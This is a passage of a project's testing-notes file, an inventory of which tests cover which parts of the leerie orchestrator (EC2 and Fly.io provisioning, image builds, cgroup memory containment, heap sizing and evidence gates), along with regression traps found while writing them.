# Testing notes

This file is the per-feature / per-incident testing coverage inventory:
which test file covers which surface, and the specific traps that shipped
once and are now pinned against regressing. It is separated from
`CLAUDE.md`'s `## Testing` section (which keeps only load-bearing
operational rules — concurrency, PATH, subreaper, mid-run-edit,
`jq`/`shellcheck` gating — plus a pointer here) per the "Commit messages
are the permanent record" principle in `CLAUDE.md`: historical per-incident
detail belongs in a durable record, not perpetually accreting in the file
loaded into every session.

No coverage target is set — the suite was introduced from scratch and a
number now would be arbitrary.

## Running the suite

`pytest tests/` from the repo root. Tests cover the deterministic
enforcement functions (`resolve_leerie_root`, `resolve_source_of_truth`,
`resolve_runtime`, `gather_answers` validation gate, `_retryable_failure`,
`check_merge_committed`, `_validate_result`, `_validate_plan`,
`_validate_run_json`, `_derive_run_status`, `_load_blt_config`,
`resolve_blt`), including a coupling test that the retry-policy markers
match the live check-function strings.

**The suite runs in its own HOME.** `tests/conftest.py` points `HOME` at a
fresh temporary directory before any test module is imported, with the git
identity CI sets globally, and an autouse fixture fails any test that
points it back at the user's (`REAL_HOME` holds that path, for a test that
reads a cache there on purpose: the pnpm fallback check uses the user's
corepack cache, without which corepack fetches the newest pnpm). The
launcher resolves its state dir to `$HOME/.leerie/<repo>` and makes `logs/`
there before any verb, so `test_re_seed` and `test_version_flag` wrote
`~/.leerie/_self/logs` and `.owner` into the user's run state; both now
pin `LEERIE_STATE_DIR` to `tmp_path` as well.

## Launcher AWS / EC2 knobs

The `--aws-region`/`--aws-profile` knobs (which region/profile leerie
itself uses when provisioning `--runtime ec2` machines, distinct from the
AWS SDK's own credential-chain env vars) are **launcher-owned**, covered in
`tests/test_resolve_aws_launcher.py`. They were orchestrator-resolved until
2026-08-10, into `args.aws_region`/`args.aws_profile` — which nothing read,
since the orchestrator runs inside the container where a host-side
provisioning region is meaningless. The launcher, the only real consumer,
honoured `LEERIE_AWS_*` alone, so **the documented CLI flag and
`leerie.toml` keys were both silently inert while the env var worked.**
Resolution now runs in the launcher via `_resolve_ec2_knob`, deliberately
**above the top-level verb dispatch** — `accept-blocked`/`stop`/`kill`/
`finalize` each read `LEERIE_AWS_*` inside their own arms, so resolving
beside the `--ec2-*` knobs would have fixed only the main dispatch. The
block is *extracted* from the real launcher by the test rather than
reproduced (see `test_no_duplicate_state_walks.py` for why), and its
load-bearing case asserts the resolved value **reaches the consumer's
argv** (`_aws_region_profile_args`) — the deleted
`tests/test_resolve_aws_prefs.py` pinned the argparse flag and the resolver
and passed for months while the value reached nothing.
`tests/test_no_dead_resolutions.py` generalises that: no
`args.X = resolve_Y(...)` may go unread. It is the sibling
`tests/test_no_dead_functions.py` cannot be — that one scans for
unreferenced *functions*, and these resolvers **were** referenced, by the
dead assignments themselves. Its reader count excludes each assignment's
own RHS (every resolution passes its current value in as the CLI tier);
without that exclusion the sweep reports zero dead resolutions on a tree
that had two.

The launcher-side EC2 instance-shape vars (`LEERIE_EC2_AMI`/
`_INSTANCE_TYPE`/`_KEY_NAME`/`_SECURITY_GROUP`/`_SUBNET_ID`, distinct from
the region/profile prefs above) are covered in
`tests/test_resolve_ec2_vars.py`: the bash `_resolve_ec2_knob` CLI > env >
`leerie.toml` > (no default) ladder — **extracted** from the launcher at
test time by `_extract_resolve_ec2_knob()`, not reproduced. It was a
hand-written copy until 2026-08-10, body-blind *by construction*: the
tests executed a string literal defined in the test file, so no change to
the launcher could reach them, while `test_block_present_in_launcher`
pinned only the helper's name plus the flag/toml-key strings and never its
logic. `tests/test_no_duplicate_ec2_knob.py` keeps it the only
implementation — one of a family of guards of this shape, alongside
`tests/test_no_duplicate_state_walks.py` and
`tests/test_no_duplicate_launcher_splitters.py` (guards the shared
derivation in `tests/launcher_blocks.py`), generalised over eight bash
blocks by `tests/test_no_duplicate_launcher_blocks.py` — with its marker
anchored to the **start of a line**, since a reproduction opens the body at
column 0 while a legitimate reference (`src.index("_resolve_ec2_knob() {")`
inside an extractor) is always quoted mid-line; matching the bare token
would flag the very extractors the guard exists to encourage.

**A falsification trap worth remembering:** the first attempt to prove the
old copy was blind deleted the helper's `[ -f ]` guard, which passes either
way (removing it is behaviourally inert — grep on a missing file already
fails silently). Inverting the CLI/env precedence is the sabotage that
discriminates (5 failures with the extraction, 0 with the copy). A
falsification that changes no observable proves nothing.

Also covered: per-var isolation, `=`-form CLI flags, the env-forwarding
denylist guard (these vars must never leak into the container), and
`ec2-lib.sh`'s `_resolve_ec2_var` required-var-read contract (prints on
success, actionable "not set — required for --runtime ec2" error + rc 1 on
an unresolved var, never a bare `${VAR:?}`).

The zero-config EC2 defaults add one more launcher knob,
`LEERIE_EC2_INSTANCE_PROFILE` (the IAM instance profile attached at
`run-instances`; unset means leerie creates and tags its own). Its
override-wins/creates-nothing contract is pinned in
`tests/test_ec2_defaults.py` (see *EC2 zero-config defaults, AMI bake and
cleanup* below); the sibling `--ec2-*` knobs keep the ladder above.

## EC2 zero-config defaults, AMI bake and cleanup

These files drive the real scripts under `scripts/remote/` against stubbed
`aws`/`ssh`/`sudo` binaries (no network, no real AWS). `tests/conftest.py`'s
`_ec2_tests_isolated_home` gives every EC2 test module a throwaway `HOME`:
`run_bash` merges `os.environ`, and `ec2_default_key_file` writes under
`$HOME/.leerie/.ec2-keys`, so a test leaving `LEERIE_EC2_KEY_NAME` blank once
dropped a stub key into the developer's real home (`~/.leerie`, which is also
the install checkout).

- `tests/test_ec2_ensure_ami.py` (`ec2-ami.sh`'s `ensure_ami`): a cache miss
  bakes in order (stock-AMI lookup, bake instance, payload, stop,
  `create-image`) and the second call is a cache hit with no further
  `run-instances`; a failing payload (`SSH_FAIL`) terminates the bake
  instance and never calls `create-image` (bake teardown on failure);
  SIGINT mid-bake also terminates, and SIGINT while `run-instances` is still
  in flight (no id yet) terminates the instance found by the bake's
  `leerie:bake` nonce tag; the bake launch carries
  `AssociatePublicIpAddress=true` with the subnet/SG override, the nonce tag,
  `-i <key>` on every ssh and `LEERIE_BAKE_REGION` for the payload; the
  sources ship through `ec2_tar_pipe` (`sudo -n sh -c … tar -xzC
  /tmp/leerie-bake`) before the script runs *from that copy* with zero bytes
  on stdin (never `bash -s`), and every bake ssh uses the bake instance's own
  known-hosts file; the image poll outlasts 45 pending states (more than the
  CLI waiter's 40), a `failed` image is deregistered on the first poll, and
  `LEERIE_EC2_AMI_WAIT_S` bounds the wait;
  `LEERIE_EC2_AMI` set makes no AWS call at all; a changed content hash
  (Dockerfile edit under a throwaway repo root) rebakes and tags the new
  image with the new hash. `tests/test_ec2_ami_lookup.py` pins the
  newest-*available* pick with images listed out of date order and a newer
  one still pending, parsed from JSON (no `--query`).
- `tests/test_ec2_bake.py` (`ec2-bake.sh`, the instance-side script): pins
  and apt packages derived from the Dockerfile; the env file derived from
  `ENV` lines, proven on a synthetic Dockerfile whose values exist nowhere
  else (`$PATH` expanded, a `RUN echo ENV …` line ignored), and complete
  against the real one; it is written before, and sourced for, `mise
  install`; `ec2-user` is cloud-init's default user with passwordless sudo
  and no key is baked in — proven by executing the script's own cloud-cfg
  heredoc with a group name and comparing every key; `tmp.mount` is masked
  (disk-backed `/tmp`) before `cloud-init clean`, which runs last; the
  baked `leerie-instance-setup` (container-entry.sh's boot-time half) is
  executed against a fake cgroup root and meminfo and writes the same
  slice memory cap container-entry.sh computes (14 GiB for 16 GiB, the
  1 GiB floor for 4 GiB), honours the `max` opt-out, and re-creates
  `/tmp/.cache` 1777; `leerie-instance-setup.service` is an enabled oneshot
  root unit running that setup, and no broker service exists (the launch
  wrapper spawns the broker and hands over its descriptor); leerie's home is
  chowned after its dirs exist; the SSM agent prefers the regional bucket.
- `tests/test_ec2_defaults.py` (`ec2-defaults.sh`): per knob, the default
  and the override. Instance type; subnet (public subnet in the default VPC,
  override wins with no AWS call, no default VPC fails naming the fix);
  security group (created and tagged `leerie:managed=true`, 22/tcp from the
  egress CIDR only, reused on a second run, a changed egress IP is *added*
  and the old one kept with no revoke, a group with the pre-rename
  `leerie=managed` tag is reused, a same-named group leerie did not create
  is refused, override creates nothing, a `0.0.0.0/0` CIDR is refused); key
  pair (0600 pem under `~/.leerie/.ec2-keys/<account>/<region>/`, never the
  per-repo state dir; a second repo reuses it without error; regions get
  distinct files; legacy-tagged key reused, untagged same-named key refused,
  key-in-AWS-but-pem-missing fails with the fix, override creates nothing);
  instance profile (created and tagged; override wins); with every knob set
  no `create-*` call happens. The transport half pins `ssh -i` ahead of the
  target in the tar-pipe argv, its absence without a known key, the
  fallback to leerie's own key in a process that never received
  `LEERIE_EC2_SSH_KEY_FILE`, no guess for an operator key, and the rsync
  ssh wrapper. A region set only through `AWS_DEFAULT_REGION` (which
  preflight accepts and `aws configure get` never reads) still resolves the
  key path via `_ec2_region`; a key pair left by the per-repo layout has its
  pem moved into place with no new key pair created; and the known-hosts
  file is per instance id at `ec2_tar_pipe`, `_ec2_fetch_ssh` and the rsync
  wrapper, differs for another instance, and is absent without an id.
- `tests/test_ec2_provision.py`: `provision_instance` leaves
  `LEERIE_EC2_SSH_KEY_FILE` set in the *calling* shell, so the later seed
  and fetch ssh calls carry `-i` (the defect: the key pair was resolved in
  `$(...)` and its export died with the subshell); `run-instances` retries
  while EC2 rejects a just-created profile (`InvalidParameterValue` naming
  `iamInstanceProfile`), not on other errors, not without a profile, and
  only within `LEERIE_EC2_IAM_RETRY_BUDGET_S`.
- `tests/test_ec2_transport.py`: `ec2_remote_exec` runs its command as
  `sudo -n bash <decoded file>`, fails (not a silent success) when sudo is
  refused and no rc sentinel comes back, and `ec2_tar_pipe` extracts under
  `sudo -n`; the fetch ssh and rsync receiver are elevated too. Neither
  transport lands as root (DESIGN §6).
- `tests/test_ec2_decide_teardown_auto_finalize.py` and
  `tests/test_decide_teardown_auto_finalize.py` pin that neither teardown
  is a second owner of the push choice (DESIGN §6 *One push choice per
  run, on every runtime*): a sidecar `host_no_push` (true or false) or
  `NO_PUSH=true` on the tearing-down launcher leaves the ordered calls at
  fetch → `host_finalize` → terminate/destroy, `host_finalize` being the
  reader of `run.json.no_push` (whose skip `tests/test_remote_push_choice.py`
  drives). `tests/test_ec2_provision.py` pins that `provision_instance`
  writes no push field into `ec2-instance.json`.
- Both teardown files also pin the launcher's STAGE-cleanup hook
  (`_remote_launcher_exit_cleanup`): it runs once, last, on the `exit`
  pass (after an INT-style pass that skips it), also when the
  machine/instance is left running after a failed sync, and an INT pass
  alone keeps STAGE — a Ctrl-C the launcher survives must not strip the
  credentials seeding still needs. `tests/test_teardown_trap_registration.py`
  drives the real `provision_machine` / `provision_instance` and reads the
  traps they leave: EXIT is `decide_*teardown exit`, INT and TERM the bare
  form; the two resume paths carry the same split.
  `tests/test_ec2_launch_env.py` executes the launcher's real hook — the
  keepalive is killed and STAGE removed — runs it under `set -u` with
  nothing staged, and as an EXIT trap under `set -euo pipefail` with the
  keepalive already gone (bash 3.2 used to end the trap on the failed
  `kill` and leak STAGE); the launcher's three STAGE traps each tolerate
  a failed `kill`. Without it every remote run leaked a
  `cfg-*` dir of staged credentials (DESIGN §6 *Finalization parity*).
- `tests/test_ec2_launch_env.py` also pins that the shared launch suffix
  forwards the orchestrator argv unchanged (no `--no-push` of its own, so
  `resume <run-id>` keeps the verb first — a leading flag once made a real
  EC2 resume reject its own run id), and that the orchestrator splits the
  run id off a forwarded `resume` argv.
- `tests/test_ec2_launch_env.py`: renders the launcher's EC2 `child_env`
  heredoc and executes it: the baked `leerie.env` overrides the session env,
  splits on the first `=`, and the wrapper's own `HOME`/`USER_REPO`/`TZ` win
  after it; an operator AMI without the file keeps the session env.
- `tests/test_ec2_resume_instance.py`: resuming from a new egress IP adds it
  to the leerie group *attached to that instance* (old rule kept), after the
  start and before the ssh target is resolved, even when the resuming shell
  has no group id; an attached operator group is never changed and no group
  is created; an already-admitted IP changes nothing.
- `tests/ec2_stub.py`'s shared SSM stub refuses (exit 97) any command not in
  the exact `sudo -n bash <file>` wrapper shape, so the provision, seed and
  fetch tests exercise the real elevated wrapper, not a lenient decode.
- `tests/test_launcher_env_forwarding.py`: every launcher-only EC2 knob
  (the six instance-shape knobs plus the key file, SSH CIDR, IAM retry, AMI
  wait and bake budgets) stays out of the local container, with a control
  showing the same harness forwards an ordinary knob.
- `tests/test_ec2_cleanup.py` (`ec2-cleanup.sh` and `leerie prune`'s AWS
  section): tagged-only prune. The stub ignores `tag-key` filters, so
  untagged lookalikes reach the script and its client-side re-check is what
  is exercised. Dry-run is the default and changes nothing; `--apply`
  removes exactly the tagged set (and leerie's own pem at its
  account/region path); an untagged snapshot of a tagged AMI, an
  AMI in use by a live instance, a still-attached security group and an
  in-use or untagged IAM role are all left alone; `--keep-current` spares
  only the matching AMI; report mode never deletes; unknown options are
  rejected before any AWS call. Launcher integration: `prune` without
  credentials skips AWS and succeeds, with credentials a dry run lists
  tagged resources and deletes nothing, `--apply` deletes tagged only.

`tests/test_ec2_decide_teardown_auto_finalize.py` pins `decide_ec2_teardown`'s
clean-exit order (fetch, finalize, terminate): finalize failure leaves the
instance running, an unfinished run skips finalize but terminates, a sync
failure or non-clean rc never finalizes, and rc 130 (detach) neither
finalizes nor terminates. It parses `run.json` with real `jq`, so it is
gated on `HAS_JQ` (module-level `skipif`); `tests/test_jq_gate_wiring.py`
lists it in `GATED_MODULES` and asserts it imports `HAS_JQ` and carries the
`skipif`, so the file skips cleanly in the jq-less image instead of failing.

## Fly.io remote surface

The remote (Fly.io) bash surface — `ensure_image`, `provision_machine`,
`stop_machine`, `decide_teardown`, `resume_machine`, and `lib.sh`'s
`update_run_json` — is tested via bash-harness subprocess tests with
stubbed `flyctl`.

Fly **volume** reaping is covered in `tests/test_provision_volume.py`: Fly
volumes outlive their machines by design (no platform-side lifecycle hook
— *"a Machine can be destroyed without destroying its volume"*), so every
path that kills a machine must reap the volume itself, and three paths
silently did not. The tests pin `destroy_volume` reaping with an **empty**
`LEERIE_MACHINE_ID` (it must not live behind `destroy_machine`'s early
return — that made the volume block unreachable exactly when the machine
had already died); `_resolve_volume_id_from_run_dir` **falling through** a
`fly-machine.json` that lacks `volume_id` to `run.json` (provision writes
the former conditionally, the latter always); `_resolve_volume_id_from_fly`
reading `config.mounts[].volume` out of `machine list --json` (the stub
emits the shape measured against a live machine — `machine status` has no
`--json` flag, so it is deliberately unused); and end-to-end that
`kill --machine-id <id>` with **no run dir** still reaps, with the
load-bearing ordering asserted by call index: **Fly lookup → machine
destroy → volume destroy** (the volume→machine link vanishes with the
machine, but Fly refuses to destroy a still-attached volume, so the reap
must sit between those two events). Harness note: the launcher's state-dir
override is `LEERIE_STATE_DIR`, **not** `LEERIE_STATE_HOST_DIR` — setting
the latter silently resolves to the real `~/.leerie/...` and the test
asserts nothing.

The local per-repo image surface — `resolve_repo_image_tag`, `build_repo_image`, and `ensure_base_in_worker_ns`
(copies the base from leerie's containerd namespace into the one BuildKit's
worker reads, `default` in the harness's `buildctl` stub, before the derived
build so `FROM $BASE_IMAGE` resolves locally; `tests/test_build_repo_image.py`
pins that the copy fires and precedes the build, the skip when the copy
there has the base's id, and the copy again when its id differs; and,
for DESIGN §6 *The base a repository's build reads is where BuildKit reads
it, with the base's id, or the launch stops*, that the copy goes through
`base.tar` in the launch's 0700 build directory, is gone before the build,
and is checked by id after the load, and that a failed export, a failed
load, a different id, a disk too small, an unreadable size or a base with
no id each stop the launch before any build with what failed, 6 cases) — is
tested via bash-harness subprocess tests with stubbed `git`, `nerdctl` and
`buildctl`.

Leerie's generated Dockerfile is tested only by its own build (DESIGN §6½;
review round 35, execution R35E-1), in `tests/test_build_repo_image.py`: a
launch whose generated file, context, version and base match the recorded
image runs no build at all, and the one that builds runs the repository
image's two builds and nothing else
(`test_an_up_to_date_generated_image_runs_no_build`).

*The repository image holds no dependency* (DESIGN §6½; OPEN-ISSUES #23) is
pinned on the launcher side by running the launcher's real per-repo image
block, cache-mount section and shim function, with only `nerdctl` stubbed.
`tests/test_build_repo_image.py`: a tree holding Gemfile.lock, Cargo.lock,
go.mod/go.sum and pnpm-lock.yaml, with `setup_packages`, generates exactly
the sentinel, `ARG`/`FROM`/`USER root` and one apt `RUN`, built once and
recorded as `<key> <digest>`
(`test_lockfiles_and_setup_packages_generate_only_the_apt_layer`); the same
lockfiles without `setup_packages` generate and build nothing
(`test_lockfiles_without_setup_packages_build_no_image`); a lockfile bump
rebuilds nothing (`test_a_lockfile_change_rebuilds_nothing`); a generated
file whose build fails stops the launch after one build, with no fallback
(`test_a_generated_image_that_does_not_build_stops_the_launch`).
`tests/test_resolve_repo_image_tag.py::test_lockfiles_without_setup_packages_resolve_no_tag`
checks the tag side.
`tests/test_repo_image_keyed_by_inputs.py` runs the launcher's decision block in real bash
with real git checkouts and `leerie_lock`: identical inputs from two checkouts share one tag
and one build; a differing Dockerfile, context, base id or layout gives another; the record
and lock live under the host dir; a retagged digest is rebuilt. `tests/test_dockerfile_bake_from_capture.py`: a
config.toml still holding `language_installs`/`bake_language_deps`
generates the same bytes as one without them, and is noted once.
`tests/test_launcher_cache_mounts.py` runs the launcher's cache-mount
section: the container gets mise-data only, with no Bundler mount, no
`BUNDLE_*` variable and no `~/.cache/leerie/bundle` directory.
`tests/test_worker_root_view.py`: `apply_worker_env` never overrides a
variable leerie set, so a stage's `BUNDLE_PATH=/opt/bundle` loses to the
run's store, through the function and, in the container profile, through
the real shim. Each was falsified against 0.65.0's launcher and shim (the
shim-level one skips on a host that cannot build the isolation).

A generated Dockerfile is leerie's output, never the repository's (DESIGN
§6½; OPEN-ISSUES #18), in `tests/test_launcher_per_repo_image.py`: a
committed `.leerie/Dockerfile` carrying the mark stops the launch before
any build, naming `git rm` and deleting the first line as the ways out
(`test_a_committed_generated_dockerfile_stops_the_launch`; a submodule's
too); the same file with its first line deleted is built byte for byte;
an untracked marked file is not read, the configuration's packages are
built instead, and it is left as it was
(`test_an_untracked_generated_dockerfile_is_not_read`); the first build's
`-f` file holds the generated bytes even with a stale copy in the checkout
(`test_the_image_builds_the_generated_bytes_not_the_checkouts`, the stub
`nerdctl` copying it out through `FIRST_BUILD_OUT`); generation leaves the
checkout's `.leerie/` as it was (`test_generation_writes_nothing_in_the_checkout`).
On Fly the per-repo tag is the generated bytes' (`tests/test_fly_per_repo_image.py::test_set_fly_per_repo_image_keys_the_generated_bytes`).
Falsified live, one mutation at a time, each restored: the old tracked
gate (the committed and submodule tests fail); `_repo_image_prepare`
ignoring `$_REPO_DF_GEN` (16 fail, the generated-bytes and Fly tests among
them); the generated file copied into the checkout (2 fail); the Fly gate
on the checkout file (1 fails); an untracked marked file read as the
repository's (2 fail). Harnesses read what the image builds through
`tests/repo_image_block_extract.py::BUILT_DOCKERFILE`.
Falsified live (measured 2026-11-03), each restored: the mark not
written, the reuse warning removed, the mark written for every image, and
the old wording each fail their case.

An image is keyed on the repository Dockerfile bytes leerie read (review
round 29, isolation F4): with a committed `.leerie/Dockerfile` linked to a
file outside the checkout, the reuse block refuses the link before any
reuse decision even when the stored hash is that file's digest and the image
is present (`tests/test_resolve_repo_image_tag.py::test_a_linked_dockerfile_is_never_read_nor_reused`),
and `_set_fly_per_repo_image` names no Fly tag from that file's digest
(`tests/test_fly_per_repo_image.py::test_a_linked_dockerfile_is_never_read`).
Falsified: with the digest taken by path (`sha256sum`) again, each fails —
the local block reports the image up to date and runs it, and the Fly tag
carries the linked file's digest. In a full launch `_checkout_config_links`
refuses a linked `.leerie/Dockerfile` first; these pin the sites
themselves.

A repository image is named by its build inputs (review round 29, isolation
F2, kept by the per-image record): checkouts with identical inputs share one
name and one build under the host lock, and different inputs get distinct names; an image reused is run by the
digest recorded when it was built from these inputs (`REPO_IMAGE_REF`); a tag that
names another digest is rebuilt and the new digest recorded and run; a hash
file that records no digest reuses nothing. The shared `nerdctl` stub
(`tests/repo_image_block_extract.py`) answers the repository image's
`RepoDigests` with `$STUB_REPO_DIGEST`, present once a harness's `build`
branch has run. Falsified: with the launcher before this change, all four
fail.

On Fly, an image is pushed under exactly the tag asked for and a machine
starts from the digest leerie pushed (review round 29, isolation F1).
`tests/test_build_push_modes.py`: the remote builder's `--image-label` is
the requested tag's label; a tag outside `registry.fly.io/<app>` is refused
before flyctl runs; `--digest-file` records the digest a registry holds
under the tag; `--layout-base` refuses a pushed image that is not the
base's layers plus one with its configuration, and reports no digest for
it; `--no-run` builds and pushes a repository's own stage without the
local build's entrypoint check and smoke run, which start it (2 cases;
fails with the guard removed), and `--target` is an unknown argument
(fails with it accepted again). `tests/test_registry_image.py` drives `scripts/remote/registry_image.py`
against `tests/fake_registry.py` (a loopback registry behind a Bearer token
challenge): the digest, a registry whose digest disagrees with the body,
the layout rule and each way to break it, labels left out, a linux/amd64
pick from an index. `tests/test_fly_per_repo_image.py` and
`tests/test_ensure_image.py` run the launcher's `ensure_image`: the cache
records `<tag> <digest>` (and the base digest for a repository image); a
repository image is two pushes (DESIGN §6 *One image, two roots*): the
repository's Dockerfile, byte for byte, on the base's digest under
`<tag>-repo` with `--no-run` and no target, then leerie's, `FROM` the base's
digest and that push's digest, under its own tag with `--layout-base`; it is rebuilt when cached on another base; a
cached tag without a digest is no hit; and the Fly branch hands
`provision_machine` the digest reference. Falsified: with `build-push.sh`
before this change, 7 of `test_build_push_modes.py`'s tests fail; with the
launcher before it, the Fly-branch wiring test and every new
`ensure_image` test fail. A repository image cached in another layout, or
with none recorded, is rebuilt
(`test_ensure_image_per_repo_in_another_layout_is_rebuilt`; fails with the
layout condition dropped), and a run the launcher started on a repository
image whose image has no worker root stops before anything runs
(`tests/test_worker_root_view.py::test_a_run_started_on_a_repository_image_needs_its_worker_root`;
fails with the check removed) (review round 29, execution L2).

## Worker cgroup containment

Worker cgroup containment (DESIGN §6 *Memory containment*) is tested in
two files: `tests/test_cgroup_helpers.py` covers the orchestrator-side
broker clients (`_cgroup_probe`/`_cgroup_create`/`_cgroup_enroll`/
`_cgroup_destroy` via a stubbed socket round-trip) and the fail-closed
`_enforce_and_record_cgroup_containment`; `tests/test_cgroup_broker.py`
covers the root broker (`scripts/cgroup-broker.py`) — protocol dispatch,
sid validation, v1/v2 path selection, and the startup **orphan sweep** —
against a fake cgroupfs.

Neither can catch **wire-protocol drift between the two**, which
`tests/test_broker_wire_contract.py` exists for: the broker composes
`slice` (4 tokens) and `stat` (5) while the orchestrator parses them, the
field count is hand-written on both sides, and until that file nothing
compared them. Drift is silent in the worst way — both parsers return
`None` on a mismatch and `None` legitimately means "containment is off",
so a drifted `slice` makes worker sizing fall back to `/proc/meminfo`
**and** turns the admission gate into a no-op, while a drifted `stat`
disables PID-exhaustion detection and memory-OOM naming, with nothing
logged and no test failing. The existing two cannot see it by
construction: `test_cgroup_helpers.py` feeds leerie's parser hand-written
fixture strings (parser vs. fixture, not parser vs. broker) and
`test_cgroup_broker.py` never touches leerie's parsers. The contract file
is the only place the two meet — the **real** broker's emitted string fed
to the **real** leerie parser, with the socket the only thing stubbed —
and it carries an anti-vacuity test proving the guard fires on an
added/removed field, plus a transposition check (right arity, wrong order)
driving the parsed values into `_worker_memory_ceiling` and the headroom
comparison. Same class as the `collect-subtrees.sh` schema duplication
elsewhere in this file, which had already drifted in production before its
guard existed.

The burst-reservation state `_active_admissions` (token → monotonic stamp,
mutated by `_await_worker_memory_admission` and
`_release_worker_memory_admission`) is **module-level** and conftest's
`leerie` fixture is **session-scoped**, so `tests/test_slice_aware_memory.py`
clears it in an autouse fixture on both sides — without that its burst
tests are order-dependent and leak reservations into every other file that
exercises the gate; a guard-the-guard test source-couples to the fixture's
`scope="session"` so a scope change forces that reasoning to be
re-examined.

`tests/test_memory_admission_degrade.py` covers the **first** admission
stage, `_degrade_max_parallel_for_wave` — the synchronous wave-entry
shrink that sizes a wave's `asyncio.Semaphore` to real headroom so the
blocking gate rarely has to act. It carries the same autouse
`_active_admissions` reset, and its load-bearing test is
`test_uses_the_same_signal_as_the_blocking_gate`: the degrade and the gate
must both read `slice_max - unreclaimable`, because two signals could
disagree about one slice — sizing a wave down against page-cache pressure
the gate then admits into. `test_is_synchronous_not_a_per_spawn_gate`
strips the docstring via `ast` before scanning for `await`: the docstring
names `_await_worker_memory_admission` on purpose, and a naive substring
check matches the prose describing the thing it forbids (the same trap the
zombie-reaper guard documents below). Those burst tests use the
**measured** production density (15 worker starts per 180 s, from real
runs' `calls.ndjson`) rather than an assumed number: an earlier revision
bounded reservations by elapsed time instead of by worker lifetime, which
stalls every real run — its tests used 5, under `max_parallel`, and passed
against the defect, which first bites at 9.

## Repo-declared heap reconciliation

The **repo-declared-heap reconciliation** (N14-16, DESIGN §6 — a repo's
own `--max-old-space-size` overrides whatever heap Node would infer from
the cgroup, so the per-worker ceiling must be reconciled against it) is
covered by `tests/test_worker_heap_ceiling_reconcile.py` and
`tests/test_worker_memory_heap_reconcile.py`, with the P9 `NODE_OPTIONS`
injection in `tests/test_node_options_injection.py` and the resolver chain
in `tests/test_resolve_worker_memory_max.py`. Four traps here are not
obvious from the test names.

1. **The two error directions are not symmetric, and the asymmetry sets
   which tests matter.** The declared heap RAISES the cage
   (`needed = declared_heap + _NODE_HEAP_HEADROOM_BYTES`), so
   over-detecting a script name only inflates the cage and throttles
   admission, while MISSING one under-sizes it and the worker OOMs — the
   failure the whole reconciliation exists to prevent. `_pm_script_candidates`
   is therefore deliberately over-inclusive, and three narrowings (abandon
   on `exec`/`dlx`, stop at `--`, drop `npx`) were prototyped and rejected
   because each introduced misses; `test_candidate_extraction_stays_over_inclusive`
   pins that intent at the unit, including a block of rows guarding shapes
   `_SEG_RE` must not break (`2>&1`, `&` inside an argument, a PM after the
   separator) — those pass under both the current and the superseded
   implementation on purpose, as a guard against the next edit to that
   regex, not a second proof of the fix.
2. `_SEG_RE` **splits before tokenising**, because testing each
   whitespace-split token against a separator set cannot see `build&&node`
   (one token); the old form lost the real script on every space-free
   separator.
3. **A config.toml fixture cannot reach the real code path** — measured
   across the five repos leerie manages, 2 of 5 declare a heap in
   `package.json` and **0 of 5** in `.leerie/config.toml`, so the original
   config.toml-only suite reported full coverage while the reconciliation
   fired on none of them. The second half of the file builds
   `package.json` fixtures for that reason. A related trap: `_write_config`
   interpolates into a TOML **basic string**, so a command containing a
   literal newline produces invalid TOML, the whole config is silently
   dropped, and the assertion is answered by BLT inference instead — one
   parametrization passed that way while testing nothing, which is why the
   newline case is asserted at the unit rather than end-to-end.
4. **`_NODE_HEAP_HEADROOM_BYTES` needs its own value pin.** Both P9's
   injection and the reconciliation derive from it (mirror images of one
   quantity that briefly disagreed, handing Node a heap 384 MiB larger
   than fits the cage), which is the coupling we want — but every
   assertion moves with the constant: setting it to `243 * 1024 * 1024`
   once left the entire suite green. `test_node_heap_headroom_is_2432_mib`
   anchors the value, and the AST pin resolves the reserve **name's
   binding** rather than merely requiring an `ast.Name`, so
   `reserve_mb = 2432  # <const>` fails.

`tests/test_decompose_share_advisory.py` covers `_warn_decomposition_share`,
whose one non-obvious test is the partial-caps case: every other test
supplies `max_total_workers`, so the `.get()` fallback is only exercised
by a caller that omits it (`run_recapture_deps`, `run_rebaser`,
`_replay_capture` each build their own minimal caps) AND only on the
branch that runs when the warning fires.

## Production-grounded evidence gate

The **production-grounded evidence gate** (DESIGN §9 — every other gate
asks whether the code matches its specification, none asks whether the
specification matches reality) is covered by
`tests/test_production_evidence.py` and `tests/test_unreviewed_subtasks.py`.
Three traps are not obvious from the test names.

1. **The field is optional in the schema and gating in the check, and
   that is ONE decision, not two.** Requiring it costs the entire
   submission rather than the one field — `_confidence_schema`'s docstring
   records that measured at 40.9% valid on `plan_overlap_judge`, with 84 of
   its 85 failures being a single required field — while gating on absence
   is what stops "optional" from meaning "ignorable".
   `test_schema_field_is_optional_at_the_top_level` and
   `test_absent_evidence_gates` are anti-vacuity partners: remove either
   and the field becomes decorative. The object is also flat with one
   required inner bool for the same decoder-corruption reason
   (anthropics/claude-code#49747).
2. **The conformer's copy must be READ, not merely declared.** It shipped
   once as a dead field — on both schemas, with exactly one call site and
   no mention in `conformer.md` — while DESIGN and IMPLEMENTATION both
   described it as consumed. It is wired **advisory** (extends
   `conf_warnings`, never `blocked_reason`), because `solution_defects` is
   deliberately the one gating conformer axis and an advisory phase must
   not gain a new way to stop a run; `test_conformer_side_is_advisory_not_gating`
   pins the distinction by inspecting the statement, not just the call.
3. **Source scans here strip comments first.** Both
   `conformance[sid] = {...}` write sites carry comments naming
   `unreviewed_subtasks` while explaining why one of them must not touch
   it, so a raw substring scan matches the prose describing what it
   forbids and fails on correct code — the same trap the zombie-reaper
   guard documents. The helper also bounds each site at its closing
   `st.save()` rather than by a character count: a fixed window was tried
   twice and truncated mid-statement both times, reporting a key as
   missing when it was merely past the cutoff. The two write sites mean
   different things — the mid-run satisfied-rescue sentinel sets
   `reviewed: False` but is deliberately excluded from
   `unreviewed_subtasks`, since a zero-commit subtask has no diff to
   review and folding it into the operator warning is how a warning
   becomes noise.

`tests/test_symptom_evidence.py` covers `check_symptom_evidence`, the
sibling — scoped by the planner's `fixes_reported_symptom` declaration,
never by an id prefix — that asks whether the reported symptom still
reproduces on the base tree. Run fa979580's N18 subtask re-fixed a leak an
earlier PR had already fixed, shipping an event-loop stall on the way.
Three traps:

1. **It is advisory and must stay that way**: the output never reaches
   `check_implementer_output`, because those issues drive
   `implementer_confidence_retries` and a retry cannot make a stale
   finding un-stale — it asks the same worker the same question — while a
   second *gating* evidence field would stack retry pressure on the
   production-evidence gate. `test_not_wired_into_the_gating_check` is the
   pin. Advisory does NOT mean ephemeral: the findings are also persisted
   to `symptom_findings` in `state.json` (results are in-memory only —
   `phase_execute` writes just `blocked` reasons out of them), cleared for
   a sid whose later attempt reports cleanly so a re-driven subtask
   carries no stale entry, and surfaced by `phase_finalize` for the
